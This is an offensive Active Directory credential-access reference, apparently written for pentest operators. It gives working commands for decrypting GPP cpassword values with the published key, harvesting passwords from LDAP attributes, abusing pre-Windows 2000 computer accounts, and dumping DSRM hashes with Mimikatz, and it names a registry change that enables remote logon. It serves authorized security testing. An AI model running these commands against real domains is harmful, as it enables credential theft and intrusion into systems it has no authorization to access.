# AD Credential Access — GPP, Attribute & Pre-Created Account Exposure

## Object/attribute-level credential exposure

### Group Policy Preferences (GPP) passwords

SYSVOL is readable by all authenticated domain users. GPP XML files
(`Groups.xml`, `Services.xml`, `ScheduledTasks.xml`, `DataSources.xml`,
`Printers.xml`, `Drives.xml`) that set local account passwords via Group
Policy store them AES-256-CBC encrypted with a published key (MS14-025):
any domain user can decrypt them.

```powershell
findstr /S /I cpassword \\<FQDN>\sysvol\<FQDN>\policies\*.xml
```
```bash
echo 'j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw' | base64 -d | openssl enc -d -aes-256-cbc \
  -K 4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b -iv 0

# or automated
Get-GPPPassword.py -no-pass DC01
/opt/tools/gpp-decrypt/venv/bin/python3 /opt/tools/gpp-decrypt/gpp-decrypt.py -c j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
netexec smb 10.10.10.10 -u Administrator -H <hash> -M gpp_password
```

**Impact caveat**: if the built-in RID 500 Administrator's password was set via GPP, this hits
every machine the GPO applies to (RID 500 is also immune to PtH lockout restrictions — see PtH).
Mitigation: KB2962486 (blocks new GPP credential storage) plus purging existing XML from SYSVOL.

### Credential-revealing comments/attributes

Admins sometimes stash plaintext passwords directly in LDAP-readable
attributes — check `description`, `userPassword`, `unixUserPassword`,
`unicodePwd`, and `msSFU30Password` on every user object:

```bash
netexec ldap domain.lab -u username -p password -M user-desc
netexec ldap 10.0.2.11 -u username -p password -M get-unixUserPassword

bloodyAD -u user -p 'pass' -d crash.lab --host 10.100.10.5 get search \
  --filter '(|(userPassword=*)(unixUserPassword=*)(unicodePassword=*)(description=*))' \
  --attr userPassword,unixUserPassword,unicodePwd,description

ldapdomaindump -u 'DOMAIN\john' -p MyP@ssW0rd 10.10.10.10 -o ~/AD_DUMP/
```

### Pre-created / pre-Windows 2000 computer accounts

A computer account created with "Assign this computer account as a
pre-Windows 2000 computer" gets a default password equal to the lowercase
computer name (`SERVERDEMO$` → `serverdemo`). Same default applies whenever
a machine account's password equals its own name.

```bash
netexec ldap <DC_IP> -u username -p password -M pre2k   # enumerate candidates, obtain TGTs

# Create a test account with default password (from a domain-joined host)
djoin /PROVISION /DOMAIN <fqdn> /MACHINE evilpc /SAVEFILE C:\temp\evilpc.txt /DEFPWD /PRINTBLOB /NETBIOS evilpc
```

A successful login attempt returns `STATUS_NOLOGON_WORKSTATION_TRUST_
ACCOUNT` rather than a clean success/failure — diagnostic of the
default-password condition, not an auth failure to move past. Change the
password with `rpcchangepwd.py` once confirmed (not in the image:
operator-provisioned; a password change is a `destructive` gate), or use
`addcomputer.py ... -computer-pass <name>` to demonstrate the same
weakness by intentionally creating a matching-name account.

### DSRM credentials (extraction angle only)

DSRM is the local Administrator account baked into every domain
controller (safe-mode recovery). With admin access to a DC, its hash can
be dumped like any local SAM secret:

```
Invoke-Mimikatz -Command '"token::elevate" "lsadump::sam"'
```

By default this local account can't log on over the network while the DC
is running normally — check/flip
`HKLM\SYSTEM\CURRENTCONTROLSET\CONTROL\LSA!DsrmAdminLogonBehavior` (create
as DWORD `2` if absent) to permit remote logon with the extracted hash.
**Extraction/verification only belongs here.** Deliberately setting this
key to keep DSRM as a standing, rarely-rotated backdoor credential is a
persistence technique — see `references/persistence-misc.md` § "DSRM Password Persistence" for that half.
